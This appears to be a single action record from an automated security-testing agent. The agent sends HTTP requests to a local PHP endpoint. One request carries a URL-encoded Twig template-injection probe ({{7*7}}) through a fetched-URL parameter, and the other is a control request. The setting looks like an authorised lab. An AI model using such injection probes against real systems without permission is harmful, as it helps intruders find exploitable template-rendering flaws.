# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"twig_enc_path","params":{"form":{"url":"http://127.0.0.1:4455/%7B%7B7*7%7D%7D"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"将 Twig 表达式 URL 编码后放入 path，验证后端 404 回显内容是否被 Twig 渲染","tool_name":"do_http_request"},{"identifier":"twig_ctrl_path","params":{"form":{"url":"http://127.0.0.1:4455/abcdef"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"404 路径回显对照基线","tool_name":"do_http_request"}],"identifier":"test_twig_render_of_fetched_404"}
```

